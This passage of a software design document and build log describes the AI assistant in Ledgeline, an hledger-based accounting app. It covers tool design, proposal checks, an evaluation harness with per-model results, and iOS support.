- **Email.** Receipt emails are HTML tables. Convert the HTML to text with a
  converter that renders `<table>` as a table (candidate: `html2text`, to be
  checked in the spike), never by stripping tags.
- **Check the arithmetic, don't trust it.** After the model proposes an
  extraction, Ledgeline checks it in Rust: line items sum to the subtotal,
  subtotal plus tax and fees equals the total, and, for a split, the split
  equals the bank charge it replaces. A mismatch is shown on the proposal card
  and sent back to the model, so it never reaches the books silently. This
  catches dropped or invented lines, not swapped prices: the spike's rotated
  prices summed correctly (§2.4). Pairing is protected by keeping rows intact.
- **Spike first.** WP9 starts by running both PDF extractors and the HTML
  converter on a fixture set before anything is built on them: an Apple
  multi-item invoice, a utility bill, an Amazon order email, a restaurant
  receipt with tip, and a scanned receipt. Each fixture has golden line items
  (made-up data, never real documents). Whatever passes becomes the
  implementation; if neither PDF extractor rebuilds the tables, page images to
  a vision model become the default for PDFs.

## 9. Help: docs and the system prompt

**Docs.** Two corpora, both offline:

- hledger's manual, embedded in the `hledger` binary (`hledger help`,
  ~490 KB / ~11k lines for 1.52), split by heading at startup and cached per
  hledger version; plus `hledger CMD --help`. iOS has no hledger, so a
  snapshot of the manual sections ships in the app bundle.
- Ledgeline's own `docs/` (~1 MB of markdown), embedded at build time like the
  SPA and split by heading.

Retrieval is BM25 over sections (a few hundred lines of Rust, or `tantivy` if
it earns its size; no embeddings model to ship or run). The model calls
`search_docs`/`read_doc`; the system prompt doesn't preload the manuals,
because a local model's context can't hold them.

**System prompt** (assembled per session, short, versioned in the repo):
what Ledgeline is; that journals are hledger plain text; the data tier and
the tools it allows; the rules (cite datasets, never invent numbers, propose
don't write, use bulk edits for large changes, say "I don't know"); the
ledger's facts (base currency, account types, date range, file layout:
from existing endpoints, no amounts); pointers to the most useful doc sections.
For shell-script requests: scripts are *shown*, never run, and must use only
`hledger` and `ledgeline` CLIs; the reply notes they run outside Ledgeline's
sandbox.

## 10. Build plan

Each WP is one PR-sized unit with tests and docs. Effort assumes the usual
pace. Order makes the first shipped slice low risk (no writes).

| WP  | What                                                                                                   | Size      |
| --- | ------------------------------------------------------------------------------------------------------ | --------- |
| 1   | `ai` feature, provider trait over `genai`, profiles in prefs, keys in keychain, `/api/ai/status`, local/hosted classification, capability discovery. **Spike done 2026-11-27 (§2.4).** Remaining: run web + e2e suites with the feature on (`preserve_order`). | M, 2–3 d |
| 2   | Agent loop: sessions, streaming (SSE + polling fallback), cancel, token budget, tool dispatch with tier enforcement, transcript limits. Fake provider for tests (scripted tool calls). | L, 5 d |
| 3   | Help tier: docs index (hledger manual + `docs/`), `search_docs`/`read_doc`/`hledger_usage`, system prompt. Chat panel UI (`mod+j`), hidden when unconfigured, settings page. | M, 4 d |
| 4   | Read tier: `list_files`, `read_file`, `grep`, `hledger` allowlist, `ledgeline_report`, `find_entries`, `accounts`; per-turn "sent to" disclosure. **First shippable slice.** | L, 5 d |
| 5   | Datasets + `transform` + results pane (table, charts), provenance, xlsx/PNG export, numbers-in-prose check. | L, 6–7 d |
| 6   | Proposals: edit vocabulary, `MemVault` staging, re-parse + `hledger check`, invariants, diff UI, approve subset, conditional apply. | L, 6–7 d |
| 7   | Changesets: pre-images, undo with revision check, changeset history (last 50, across restarts). | M, 3 d |
| 8   | Bulk edits (§7.5) incl. `move_amount_into_price`; house-refactor fixture as an end-to-end test. | M, 4 d |
| 9   | Attachments (§8): extraction spike on the invoice fixture set first, then email, PDF table rebuilding, image/vision, the arithmetic checks, extract-to-proposal flow. | L, 5–6 d |

**Evaluation harness (alongside WP2–8).** A `just ai-eval` target that runs
a fixed set of tasks against fixtures (never real books) with a configured
local model and scores them: did it call the right tools, did the dataset
match the golden numbers, did the proposal pass its invariants. This is how
we tell users which models are fit for which tier, and how we catch prompt
regressions. Not in CI (needs a model); recorded results checked into
`fixtures/ai-eval/`.

## 11. Deferred, with reasons

- **MCP** (exposing Ledgeline's tools to Claude Desktop and others, or
  consuming MCP servers). Exposing is attractive later and the tool registry
  is designed so it could be served over `rmcp`; consuming arbitrary MCP
  servers contradicts "no arbitrary tools" and is out.
- **Pseudonymization for hosted models** (§4.2).
- **Embeddings / semantic search.** BM25 over headings is enough for
  manuals; revisit if help quality is poor.
- **Background/automatic AI** (auto-categorize on import, auto-answer). Every
  AI action in this plan starts from a user message.
- **Running a model in-process** (llama.cpp bindings, Candle, mistral.rs).
  Large, platform-specific, and the user can already run `llama-server`.
  Revisit for iOS, where there is no local server to point at.
- **iOS.** The router-in-process design works there, but local models on a
  phone mean either an on-device runtime or a home server on the LAN.
  Decide after desktop ships.

## 12. Open questions

None. (Q1, an upstream genai PR, was declined 2026-11-27.)

## 13. Build log

Progress, and where the build departed from the text above (the text above
is left as reviewed; this section wins where they differ).

| WP | State (2026-11-27) |
| -- | ------------------ |
| 1  | Done. `ai` feature (default on), profiles in `ui-prefs.toml [ai]` + ledger `[ai]` override, keys in the keychain (`ledgeline.sync.ai-<id>` via bank sync's `SecretStore`), local/hosted classification (hosted must be https), discovery, status/config/profile/key/default routes. Web unit, e2e (152 passed) and `just test-integration` (4,514) all pass with genai's `preserve_order` on. |
| 2  | Done. Sessions (memory only, LRU 12), agent loop (10 tool rounds by default, per profile since Change 12, 60 s per tool, cancel wins), tier filtering + refusal, context fitting, scripted provider (`AppState::with_scripted_ai`, test builds only). |
| 3  | Done. BM25 docs over the user's hledger manual + embedded `docs/`; `search_docs`, `read_doc`, `hledger_usage`; prompt (v2). UI: Settings › Assistant, `mod+j` panel, `g a` view, safe Markdown renderer. Docs page `docs/assistant.md`. |
| 4  | Done. `list_files`, `read_file`, `grep`, `hledger` (allowlist, structured argv, JSON), `find_entries`, `accounts`, `ledgeline_report`; redacted, `<untrusted>`-wrapped. |
| 5  | Done. Datasets (exact), `transform`, `show_table`, `show_chart`, numbers-in-prose; results pane, tables, LayerChart charts, xlsx export (reports' writer) + PNG/SVG. Recipes (§6.3) done: Change 16. |
| 6  | Done. Typed edits staged on a cloned `JournalEditor`; checks: parse/balance, only-named-transactions (multiset), hledger check/accounts/commodities before vs after on scratch trees, declared invariants via hledger on both trees over a shared date span. A10 enforced server- and client-side. Subset approval re-stages. Books changed → restaged. |
| 7  | Done. Pre-images in `<config>/ai-changesets/` (owner-only, last 50), undo refuses when files changed since; Changes list in the UI. |
| 8  | Done. `bulk` (rename_account, set_tag, delete, move_amount_into_price), `declare_account`, `declare_commodity`, `add_prices` via new `JournalEditor::append_directives`. House refactor is an endpoint test, incl. a negative one. |
| 9  | Done, narrower than planned. PDF text via `pdf-extract` (rows stay together on the fixtures), email via `mail-parser` + `html2text` (HTML tables kept), images to vision models, `check_invoice` (exact arithmetic + every number must appear in the attachment). No PDFKit, no page rendering: a PDF with no text layer is refused with a hint to attach a picture. Fixtures in `fixtures/ai-attachments/`. |

Not done: a full `just ai-eval` run per recommended model (the harness is built: Change 15; a 4-task gemma4:31b run is recorded); a manual pass in the desktop app (in progress: reading, Q&A, charts and email parsing checked; changes, PDFs and other models not yet); per-model eval results in Settings; iOS (built 2026-11-29, Change 31; a bundled hledger manual is still open).

**Changes from the reviewed text**

1. **No SSE.** One long-poll route, `GET /api/ai/sessions/{id}/events?after=N&wait=ms`,
   serves the desktop webview, a browser and the iOS in-process router
   (which can't stream). Text events arriving between polls are merged.
   One code path, and testable with the in-process router.
2. **Ledgeline docs are mirrored by `build.rs`** into `crates/ledgeline-server/docs-embed/`
   (git-ignored, in the crate's `include`), like `spa/`. The nix source filter
   now admits `docs/**.md`. Contributor (`development/`) and Invoicer docs are
   left out.
3. **`hledger help` can't take `--no-conf`** ("Unknown flag"), so
   `Hledger::manual()` is the second documented exception to the `--no-conf`
   rule: fixed arguments (`help --pager=n --color=n`), static text out, only
   ever searched.
4. **The help tier gets no facts about the books** in its system prompt (not
   even account names): a hosted help profile learns nothing about them.
5. **Settings changes end open chats.** Saving or removing a profile closes
   every session, and each message re-checks the session's profile against
   the current settings (a lowered tier or `enabled = false` takes effect at
   once).
6. **`ledgeline.toml [ai]` is read-only to the app** (hand-edited, like the
   rest of that file); Settings shows what it says.
7. **Approval needs the chat idle**: approve is refused while the assistant is
   answering, so a turn can't race the write.
8. **Ledgeline writes amounts without digit groups** (the editor's existing
   rule), so generated prices read `$520000.00`.
9. **hledger rejects `commodity 1 HOUSE`** (1.40+ needs a decimal mark);
   `declare_commodity` refuses it up front. Found by the house test's hledger
   check, which is the design working.
10. **Attachments**: `pdf-extract` brings an older `lopdf` (0.42) beside the
    tree's 0.47.
11. **`POST /api/ai/discover`** lists an unsaved profile's models: body
    `{kind, url?, network?, model?, key?, profile?}` (the profile's field
    names; `url` omitted for fixed-address kinds), checked by the same
    `config::Endpoint::check` a save uses (400 with a sentence), answered
    with the check route's `Discovery` shape, under a 12 s overall deadline.
    Stores and remembers nothing. A typed `key` is used once; without one,
    `profile`'s kept key is used only when the endpoint has that profile's
    kind and origin — otherwise it is withheld and `message` says so (a kept
    key never travels to a server it wasn't saved for). No `model` → the
    list only, no `modelFound`.
12. **Tool rounds per profile.** `max_tool_rounds` in TOML, `maxToolRounds`
    on the wire, `0..=50`, default 10 (not written when 10); others refused
    on save. N rounds of tool calls, then one more request for the answer
    (tools still offered, since some providers refuse tool history without
    them, but its calls aren't run: they get an "used up" result so the
    transcript stays well formed). `0` offers no tools at all, not even the
    docs, and the prompt says tools are unavailable.
13. **`ledgeline_report` is a curated catalog** (`ai/tools/reports.rs`): 26
    read-only GET routes, each read for writes, network, processes and
    secrets (none). The model sends `{report, params}`; every param must be
    one the entry lists and pass its kind's check (date, enum, int range,
    decimal, flag, commodity, account(s), words, text), and the query is
    built from catalog names plus escaped values in catalog order. No
    report → every entry's docs; `docs: true` → one entry's. Answers are
    redacted, clipped and wrapped `<untrusted report="…">` (payees and
    descriptions come from bank data). JSON, not datasets. Left out on
    purpose: prices status (settings and auto-update state), the benchmark
    overlay (fetches and caches), sync, settings, rules, import, every POST.
    Prompt v3 prefers these reports over the `hledger` tool when one fits and
    says `search_docs` covers the accounting-concepts guide (`docs/accounting/`,
    mirrored by `build.rs`'s recursive copy).
14. **`LEDGELINE_AI_FAKE=<script.json>`** answers every assistant turn from a
    script (format on `ScriptedProvider::from_script`; sample in
    `fixtures/ai-e2e/script.json`). Same guard as `LEDGELINE_FEED_FAKE`: only
    a build with `test-fakes` (and `ai`) honours it, a release build prints
    that it's ignored; applied by `--server` and the desktop app. A script
    is an array of turns (one shared queue) or `{conversations: [{when,
    turns}]}`, picked per request by the last user message and the number of
    model turns since it, so parallel specs can't take each other's turns.
    Profiles still have to be configured (the spec PUTs one); discovery is
    skipped.
15. **`just ai-eval KIND URL MODEL [--runs N --tasks a,b --timeout S
    --key-env VAR --hosted]`** (§10). An ignored integration test
    (`tests/ai_eval/`, `real_model`) configured from the environment by the
    recipe, so the harness itself runs in `cargo test` over the scripted
    model. Tasks are TOML in `fixtures/ai-eval/tasks/` (17: help, read,
    propose, attachments incl. a hidden prompt-injection email); each run gets
    a scratch copy of `fixtures/ai-eval/books/household.journal` and drives the
    real `/api/ai/*` routes (profile, session, attachments, long-poll,
    datasets, proposal, approve). Scored on tool calls (with argument
    predicates), golden numbers from hledger (in the answer and not flagged,
    or exact in a dataset), proposal approvable/checks/diff/edit kinds, and
    forbidden tools/edits. A hosted model is refused without `--hosted`
    (the server's own classification). Vision tasks are skipped for models
    without it. Results: a table, and `fixtures/ai-eval/results/<model>-<date>.json`.
    Found while building it: `ledgeline_report` sends amounts as
    `{mantissa, places}`, which `verify.rs` didn't decode, so every correct
    figure from a report was marked "not from your books"; it now reads them.
16. **Saved reports (§6.3 recipes)** (`ai/recipes.rs`). Every dataset now
    carries an `Origin`: the source tool (`hledger`, `find_entries` or
    `accounts`) with its arguments as the tool parsed them (absent options
    and nulls dropped, so `period = "thisyear"` stays relative), plus each
    `transform` pipeline since, as parsed steps. A transform's dataset holds
    its parent's whole chain, so saving never needs the parent still kept.
    `ledgeline_report` makes no datasets (JSON only, Change 13), so it isn't a
    recipe source. Recipes live in `<config>/ai-recipes.toml` beside
    `ui-prefs.toml`, `[[report]]` tables (id, name, ledger, created, title,
    tool, arguments, transforms, view), rewritten through toml_edit so hand
    edits and comments survive; owner-only; at most 200; browser mode keeps
    the text in memory (like `[ai]`). Every recipe is listed, the open books'
    first, with `thisLedger`; one from other books can still be run.
    Routes: `GET`/`POST /api/ai/recipes`, `PATCH`/`DELETE /api/ai/recipes/{id}`,
    `POST /api/ai/recipes/{id}/run`. Available only while the assistant is
    on for these books (409 otherwise) but a run reaches no model: it replays
    through `tools::dispatch` with only `hledger`, `find_entries`, `accounts`,
    `transform`, `show_table`, `show_chart`, at read tier, in a report session
    kept apart from chats (its own LRU 12, so runs never push a conversation
    out; it can't be sent a message) whose datasets the existing dataset route
    serves. A hand-edited entry is checked before anything runs: unknown keys,
    another tool, a step that doesn't parse, a view kind that isn't one, and
    the source tool's own argument checks (`hledger_argv`, so no `add`, no
    `-f` in a query) → 400 and a `problem` in the list. Missing accounts:
    account query terms (`acct:` or a bare hledger term not negated), the
    `accounts` prefix and filters on an `account` column are matched against
    the open books' accounts and their parents; any that match nothing →
    409 naming them, nothing run. Save takes `{session, dataset, name, title?,
    view}` and holds a chart view to `show_chart`'s checks (`check_chart`,
    shared). UI: Save as report on every result view (saves what is showing,
    the user's own chart included), Saved reports list above the results on
    the `g a` view with Run/Rename/Delete (Delete asks twice); a run opens a
    normal results tab, so table, chart, Table/Chart toggle and export are the
    same.
17. **Enter in the assistant panel is the focused control's.** The panel
    isn't modal, so a page's plain-Enter binding (the journal's "Edit
    transaction", reports, holdings) took Enter from a focused panel button
    and prevented its click: Approve, Undo and the tool-call expanders were
    dead from the keyboard over those pages. The panel now clicks the
    focused button/summary/link itself (the overlays' `activateFocused`
    rule). Found while writing the e2e spec, which now covers it.
18. **Assistant e2e** (`web/e2e/assistant.e2e.ts`, server on :5090 over a
    scratch `target/e2e-ai/` copy of `sample.journal`, its own config dir,
    `LEDGELINE_AI_FAKE`): off by default, profile via the Settings form,
    digit 9, a read answer with chart and the user's Table/Chart toggle, a
    proposal approved then undone, a `ledgeline_report` answer. Skips on
    CI's release binary like `sync.e2e.ts`. The journal is opened over
    2000–2099 because `sample.journal`'s dates fall outside the default
    90-day window.
19. **Audit**: `just audit` passes. New on this branch: `ttf-parser` 0.25
    (via `pdf-extract`) carries an *unmaintained* RUSTSEC warning, not a
    vulnerability; with Change 10's second `lopdf`, the PDF reader is the
    dependency to revisit (PDFKit on Apple, §2.3).
20. **The profile is chosen per chat.** `POST /api/ai/sessions` takes an
    optional `{profile: id}` (no body = the active profile, as before); the
    session is bound to it. The assistant must still be on for these books
    (a profile active, no `enabled = false`), and the id must be in the
    global list (unknown → 404, malformed → 400). The ledger's
    `profile = "…"` (A2) is read as these books' default, where new chats
    start, not a fence: the file is untrusted and only ever chooses among
    the user's own profiles, and `enabled = false` is the way to keep the
    assistant from a ledger. Each message re-checks the session's own
    profile (not the active one): removed or changed → the chat ends
    ("settings changed"), as before; moving the default no longer ends a
    chat. `GET /api/ai/status` adds `profiles`, the ones a chat may start on
    (empty while off; a profile that needs a key and has none is left out).
    UI: a select in the chat header (panel and `g a`) when there are two or
    more, Tab-reachable, no new binding (the keymap has no Assistant group).
    Switching never carries the conversation (privacy: a Read/Propose
    transcript from a local model must not reach a hosted one): it is New
    chat (engine session closed, unapproved proposals with it) on the new
    profile, asking first (modal, focus on confirm) when the chat has
    messages or files, with the last message (or an unsent draft) put back
    in the input, unsent; attachments aren't carried, and the confirm says
    so. The pick is kept in memory for later New chats until quit; a pick
    whose profile is removed falls back to the active one, visibly. New chat
    is now `btn-primary`.
21. **History was silently dropped on llama-server routers.** In router mode
    (several models behind one llama-server), `/props` describes the router
    and reports `n_ctx: 0`; discovery stored that as the context window, so
    every request was budgeted to the 8 KB floor and `fit` dropped whole
    earlier exchanges without a word. A model asked "yes, do it" after
    proposing a plan never saw its plan. Now: discovery reads the model's own
    `/v1/models` entry (`--ctx-size` in its launch args, then `meta.n_ctx`,
    then `context_length`; `input_modalities` for vision), ignores a
    router's `/props`, and treats 0 as unknown everywhere. `fit` cuts earlier
    tool results to a stub first (the model can call the tool again) and
    keeps the user's and assistant's words; only if that isn't enough does it
    drop the oldest exchanges, and then the chat shows a notice (`trimmed`
    event). Found by Patrick in manual testing.
22. **Structured data tools; raw files move to Propose** (`ai/tools/data.rs`).
    Models wandered gathering data: for "groceries per month" gemma called
    `accounts`, then `grep` (nothing), `hledger activity` twice, then
    `register`. Two read-tier tools with structured arguments and no query
    syntax replace `find_entries` (removed; recipes were unreleased, so no
    alias):
    - `transactions {account?, description?, period? | from?/to?, min?,
      max?, tag?, sort?: newest|oldest|largest, limit?}`: filters the
      in-memory journal (the one the views read, so the parser's exact
      decimals and the `tindex` proposals cite). One row per posting of the
      matched accounts (every posting when no account is named); the whole
      match is kept as the dataset, `limit` (capped by the budget) only
      bounds the preview. Description is a case-insensitive substring of the
      whole description (payee included); tag is `name` or `name=value`
      (name whole, value a substring, case-insensitive), over the posting's,
      its transaction's and its account's and parents' declared tags, as
      hledger 1.52 inherits them (verified); `min`/`max` compare magnitudes,
      an amountless posting as zero.
    - `totals {accounts?, period? | from?/to?, interval?:
      none|monthly|quarterly|yearly, depth?, by?: account|payee|description,
      description?, tag?, sort_by_amount?}`: `hledger balance` built as an
      `HledgerArgs` and sent through `hledger_argv` (same checks) and the
      `hledger` tool's runner and JSON reader (`run_hledger`, shared), so the
      numbers are hledger's, signed as it shows them. The dataset's command
      is the real hledger line, for the provenance footer.
    - **Accounts** (both): a type word (asset(s), liability/liabilities,
      equity, income/revenue(s), expense(s), cash) selects by
      `resolve_account_type` (declared, then ancestors, then name, as
      hledger); else a name or fragment, case-insensitive: the whole name,
      else a run of whole segments, else a substring; first tier with a
      match wins, reduced to the topmost matches, subaccounts included;
      several unrelated matches are all used and listed. Nothing → an error
      naming the five closest (edit distance). For hledger they become
      anchored, regex-escaped `acct:^name$` / `acct:^name:` terms (hledger
      ANDs `type:` terms with each other and with `acct:`, verified, so
      types are resolved here, not passed as `type:`); a typed parent with a
      subaccount of another type is matched exactly, not as a subtree.
    - **Dates** (both): `period` is read here, never passed raw: hledger's
      relative words (`today`, `yesterday`, `this`/`last`/`next`
      `day|week|month|quarter|year`, spaces optional, weeks from Monday)
      against local today, else the absolute forms of the parser's own
      `date:` grammar (`ledgeline_core::parse::date_query_bounds`, now
      public). `from`/`to` are `YYYY-MM-DD`; `to` is exclusive, hledger's
      convention (the old `find_entries` said exclusive but passed the
      journal filter's inclusive `to`). Period and from/to together are
      refused. `totals` sends the resolved dates as `-p "from D to D2"`, so
      both tools cover exactly the same days.
    - Each answer leads with one line (also the chat's line for the call):
      `transactions` — count, postings, first and last date, matched
      accounts, the total of their postings per commodity (no total without
      an account); `totals` — rows, grouping, interval, accounts, dates, the
      grand total. The line is in the transcript, so its numbers pass
      numbers-in-prose.
    `list_files`, `read_file` and `grep` move to the propose tier: raw files
    are for editing, and at read they invited wandering. `hledger` stays at
    read but its description (and prompt v4) say to use it only when
    `ledgeline_report`, `totals` and `transactions` don't fit. Recipes:
    `SOURCE_TOOLS` is `transactions`, `totals`, `hledger`, `accounts`; a
    recipe keeps the account words as written and re-resolves them per
    run; missing accounts are the words that select nothing (a type no
    account has included). Eval: tasks accept the new tools (help tasks
    forbid them; read tasks' `tools_any` lists only read-tier data tools);
    harness v2 records `toolCallCount` per attempt, call and time totals in
    `summary`, and prints a calls column plus a totals line, for
    before/after comparison. No task fails on call count.
23. **Refused proposals say what to fix; the model retries** (from Patrick's
    sessions with local models, and the gemma4:31b baseline, where
    propose-bulk-rename needed 3–4 refusals and propose-recategorize never
    staged).
    - **Cause of "did not round-trip"** on a real opening-balance edit
      (`replace_postings` of a $ posting with `194028.97 HOUSE`, the equity
      leg amountless): our bug, not the model's. The surgical-edit check in
      `edit.rs` (`Expected::check`) compared every untouched posting's
      amounts exactly, including an elided leg's *inferred* amounts, which a
      replacement changes by design. So any `replace_postings` that changed
      the total on a transaction with an amountless posting was refused,
      even in one commodity. Now an untouched leg that is elided before and
      after may change its inferred amount when the entry replaced postings;
      balance is still held by `check_no_new_imbalance`. In another
      commodity without a cost the leg infers both commodities, which
      hledger 1.52 accepts (`check` passes; verified), and the proposal's
      own cost invariant then fails with the difference.
    - **Specific core errors.** `EditError::RoundTripMismatch(Option<Box<Mismatch>>)`
      names the posting (0-based) or header field, what the edit meant and
      what read back; `EditError::Unbalanced(Imbalance)` gives each
      commodity's residual (and the date when found journal-wide, or the
      count of amountless postings). Messages keep their old prefix; the
      server's status mapping is unchanged. The editor's 400 now reads e.g.
      "the transaction does not balance: its postings sum to $-8.99 instead
      of zero".
    - **Lenient, never guessing** (`ai/proposal/input.rs`): `posting` for
      `replace_postings`' `postings` and a lone number for the list;
      `postings: [n]` for `set_posting_account`'s `posting` (one element
      only); a whole-number amount or price becomes its decimal text; a
      bulk `query` sent as a list of terms with no spaces becomes the query
      they make. A fractional JSON number is refused (a float can't say
      which decimal was written), with how to write it.
    - **Actionable errors.** Every edit, op and invariant is checked and all
      problems listed (at most 10), each as "edit 2 of 5, op 1
      (replace_postings): <what>. It has keys … Expected: <example JSON>";
      an unknown kind/op lists the valid ones; a missing tag whose value
      sits under another key says `Did you mean "op": "rename_account" in
      place of "type"?`. `expand` reports every edit that doesn't expand,
      and an apply failure names its edit: "edit 2 of 5 (edit_transaction
      #16 2025-01-01 "Opening Balance"): …. The other edits had no problems
      up to this one; change only this one." A bare-number amount says it
      has no commodity. Each refusal ends: fix only what is named and call
      propose_changes (or revise_proposal with the id) again; a staged
      proposal with a FAIL says the same for revise_proposal.
    - **`show_transaction {index}`** (propose tier, `tools/propose.rs`):
      the index/date/description an edit names it by, file and line, each
      written posting with its 0-based position (an amountless one shows
      what hledger infers; `=`-rule postings listed apart), and the journal
      text, redacted like `read_file`. `transactions` rows have no position
      and drop non-matching postings, so models were counting.
    - Prompt (v4, already bumped this session): call show_transaction before
      changing postings; after a refusal or failed check, fix only what is
      named and try again up to three times before asking the user.
    - Eval: `books/home.journal` (invented) with `propose-home-commodity`
      (the §7.5 house case on an opening balance with an inferred equity
      leg) and `propose-fix-opening-balance` (one posting amount); goldens
      from `hledger --no-conf -f`. Harness test runs both through a scripted
      model, one with a refused first try. Endpoint tests: the baseline's
      bulk shapes (refused with the shape, then forgiven and staged) and
      the home case end to end (show, stage with a failing cost invariant,
      revise with `@@`, approvable). The queued scripted provider gives
      every round's first call the same default id, so harness tests that
      score a later round's result give explicit ids.
    - Not fixed here: in the baseline, propose-recategorize ended both runs
      with an empty answer after two `find_entries` calls. The session
      accepts an empty final answer silently; a nudge ("you haven't
      answered") would be the agent loop's.
24. **No certificate store no longer panics the server** (CI, 2026-11-28).
    `nix build .#tests` runs in a sandbox with no CA store, where reqwest
    0.13's platform verifier fails to build. `ai::discover::client()` had
    no fallback and ended in `unwrap_or_default()`, i.e. `Client::new()`,
    which panics; `AiSession::default()` reaches it, so every test that
    builds an `AppState` died (15 lib tests). Fix: `http_client::build` is
    the one "OS store, else bundled `webpki-root-certs`" helper (prices,
    bank sync and both assistant clients use it), and the assistant's
    clients are now `Result`s: if even the bundled roots fail, discovery
    reports "Couldn't reach the server: secure connections can't be set up
    on this computer …" and a chat gets the same as `ProviderError::Unreachable`,
    never a startup panic. Settings unchanged (no redirects, connect
    timeout, discovery's 15 s total, chat's 300 s read timeout). The price
    and sync clients keep their old last resort (`unwrap_or_default`) —
    reachable only if the bundled roots themselves fail to build.
25. **Heading off wasted proposal rounds** (2026-11-28, prompt v5, harness
    v3). From the propose eval failures on gemma4:31b (Ollama):
    - Empty replies: Ollama's gemma4 parser drops a tool call it can't
      parse (unquoted enum values, a wrongly nested edit) and the reply
      arrives with no text and no call; the loop ended "done" with nothing.
      Now the empty reply isn't kept, an `emptyReply` event is logged (a
      notice in the chat), and the model gets `EMPTY_NUDGE` naming the
      likely cause, at most `EMPTY_RETRIES` (2) times a turn, each a round.
      A third empty reply ends the turn with an error. The nudge never
      starts an exchange for `fit()`, so trimming can't keep it and drop
      the question.
    - `propose_changes` has a real schema: `anyOf` variants (not `oneOf`:
      Gemini and OpenAI strict mode take only `anyOf`), each tag an enum of
      one, `additionalProperties: false`. A test holds it to every example
      shape in `proposal/input.rs` and counts the variants. Set-tag's
      "remove" is now "leave `value` out" (null is still read).
    - Shortcuts (`tools/shortcuts.rs`): `propose_add_transaction`,
      `propose_recategorize`, `propose_rename_account`. Flat arguments;
      Ledgeline finds posting positions, declares new accounts (typed as
      their source) when the books declare theirs, and adds invariants
      that hold by construction (count unchanged/+1, only from/to touched,
      depth-1 balance when a rename stays under one top-level account).
      Add refuses an unknown account unless it is in `new_accounts` (a typo
      is not silently declared). Staged and recorded as `propose_changes`.
    - A price with no currency, in its own commodity, or in one the books
      don't have is refused at staging (it used to surface as hledger's
      commodity check failing). Books with no currencies may still price
      in bare numbers.
    - After staging, a failed built-in check says "fix the edits"; when
      only the model's own invariants fail, it is told to decide which side
      is wrong, with the house and transfer cases as examples, and to say
      why in the rationale if it narrows or drops one.
    - Eval: `emptyReplies` and `refusedCalls` per attempt and in the
      summary; empty/refused columns in the table. The shortcut tools count
      as the edit kinds they stage.
    - Measured (gemma4:31b on Ollama, 2 runs per task, 2026-11-28): 24/24
      attempts pass (v4: read 14/14, propose 6/10). propose-recategorize
      0/2 → 2/2 and propose-home-commodity 0/2 → 2/2; bulk rename is one
      `propose_rename_account` call (was 3–6 with 2–5 refused). The model
      chose a shortcut whenever one fit. No empty replies this run (v4 had
      3 dropped calls). Still wasteful: `check_invoice` is refused twice in
      every attach-amazon-email run, and the house task takes 10–11 calls.
26. **Rounds and research** (2026-11-28, prompt v6). inkling2-mini on
    llama-server passed 22/24 but averaged 4.5 calls (gemma 2.5): it reads
    the manuals before simple edits, and both home-commodity runs hit the
    10-round limit searching for `move_amount_into_price` (the user docs
    never name it) and ended with no answer.
    - The last request of a turn carries `LAST_ROUND` (tools won't run;
      answer with what you have, say what's left). Sent with that request
      only, never kept in the transcript.
    - `proposal::input::reference()` adds one searchable section per edit
      kind, op, bulk op and invariant (`ledgeline:proposals#…`), built from
      the example shapes plus a `MEANINGS` table a test keeps complete.
    - The propose tier text says the reference exists and to search only
      for what the schemas don't show.
    - Model results are published in `docs/assistant-models.md`.
27. **Recording model results** (2026-11-28, harness v4). Each model
    request logs a `usage` event (server-reported tokens, request ms; not
    shown in the chat). Results add `promptTokens`, `completionTokens`,
    `modelMs` and `stepLimits` per attempt and in the summary (with
    completion tokens per second), `toolRounds` from the saved profile,
    and a free-text `--machine` note. The server address is no longer
    written, and is scrubbed from any error text a result quotes: result
    files are committed (`fixtures/ai-eval/results`), and a tailnet host
    name is private. `docs/assistant-models.md` carries the comparison:
    gemma4 31B 24/24, inkling2 mini 22/24 (prompt v5), qwen3.6 35B-A3B
    17/24 (v6; copied $21,420.04 as $2,142,004.00, and twice announced a
    next step and ended the turn without calling it).
28. **Report amounts as decimal text** (2026-11-28). qwen3.6 35B-A3B and
    qwen3.8 27B both answered net worth as $2,142,004.00 (true: $21,420.04)
    with every breakdown figure ×100: `ledgeline_report` passed the API's
    `{mantissa, places}` through and told the model to divide. Two models
    of four didn't. `decimals()` now rewrites every `{mantissa, places}` /
    `{m, p}` pair in a report to its exact decimal string before it is sent.
    qwen3.8 27B Q8 (harness v4, first with tokens): 18/24, 0 refused, ~7
    completion tokens/s on Strix Halo; timed out on attach-amazon-email
    and propose-home-commodity.
29. **Announced, then stopped** (2026-11-28, harness v5). qwen3.6 ended
    turns on "Now let me check the home purchase transaction…:" with no
    call (llama-server likely passed an unparsed call through as text).
    `announces_next_step` (last line ends in a colon, or the last sentence
    starts "let me …" — not "let me know" — "now I'll", "I'll start by" …)
    triggers `STALLED_NUDGE` once a turn while rounds remain; the
    announcement is kept, a `stalled` event shows a notice, and the eval
    counts `stalls`.
30. **Declarations and comments kept in step** (2026-11-28, prompt v7).
    A user's house change left `account` lines for the retired accounts,
    and comments describing the old method, in a declarations-only include:
    no proposal could touch that file (the editor buffered only files with
    transactions, and `append_directives` only appends). Core:
    `JournalEditor::edit_lines` rewrites or deletes whole lines of any
    source file, buffering a directives-only file on demand (checked
    against the bytes the parse read). Only comments, blank lines and
    top-level `account` lines, never inside a transaction, periodic
    transaction or rule; each line must match its expected text; every
    transaction must come back byte-identical and periodic transactions
    and rules unchanged. Proposals: `remove_account` (the line plus its
    indented comments; refused if anything still posts to it or below it
    once all edits apply), `edit_line` (file, line, old, new; `""`
    deletes), bulk `rename_account` renames declarations in place (or
    declares the new name beside the old when postings stay behind), and a
    non-blocking **note** check names declarations a change left unused.
31. **iOS** (2026-11-29, branch `2026-11-29-ai-mobile`). The `mobile`
    FFI feature now enables `ai` and `keychain` (keyring's `apple-native`
    store, added for `target_os = "ios"`; bank sync stays hidden in the
    app). Decided by Patrick: a profile on loopback (`localhost`,
    `*.localhost`, `127/8`, `::1`, `0.0.0.0`) is skipped on the phone and
    reported in Settings; with none left the assistant is off (A1), so only
    Settings mentions it. The FFI calls `AppState::without_loopback_ai()`;
    saving or discovering a loopback profile there is a 400. LAN, Tailscale
    and hosted profiles work. No hledger on the phone, so: the `hledger`
    and `hledger_usage` tools aren't offered in a build without
    `external-tools`; `totals` sums natively (`tools/data/native_totals.rs`,
    the same dataset shape and period labels); `balance_unchanged` and
    `register_unchanged` are checked natively when there are no scratch
    trees (`proposal/native.rs`, core's `Query::matching_postings`; market
    valuation refused, so it fails per A10), which also covers absolute
    includes on the desktop; the prompt says the device has no hledger.
    The hledger manual is still absent from help on iOS (a bundled
    snapshot remains open). UI: an `assistant` section in the native menu
    (SF Symbol `sparkles`) while the assistant is on; `/assistant` sizes to
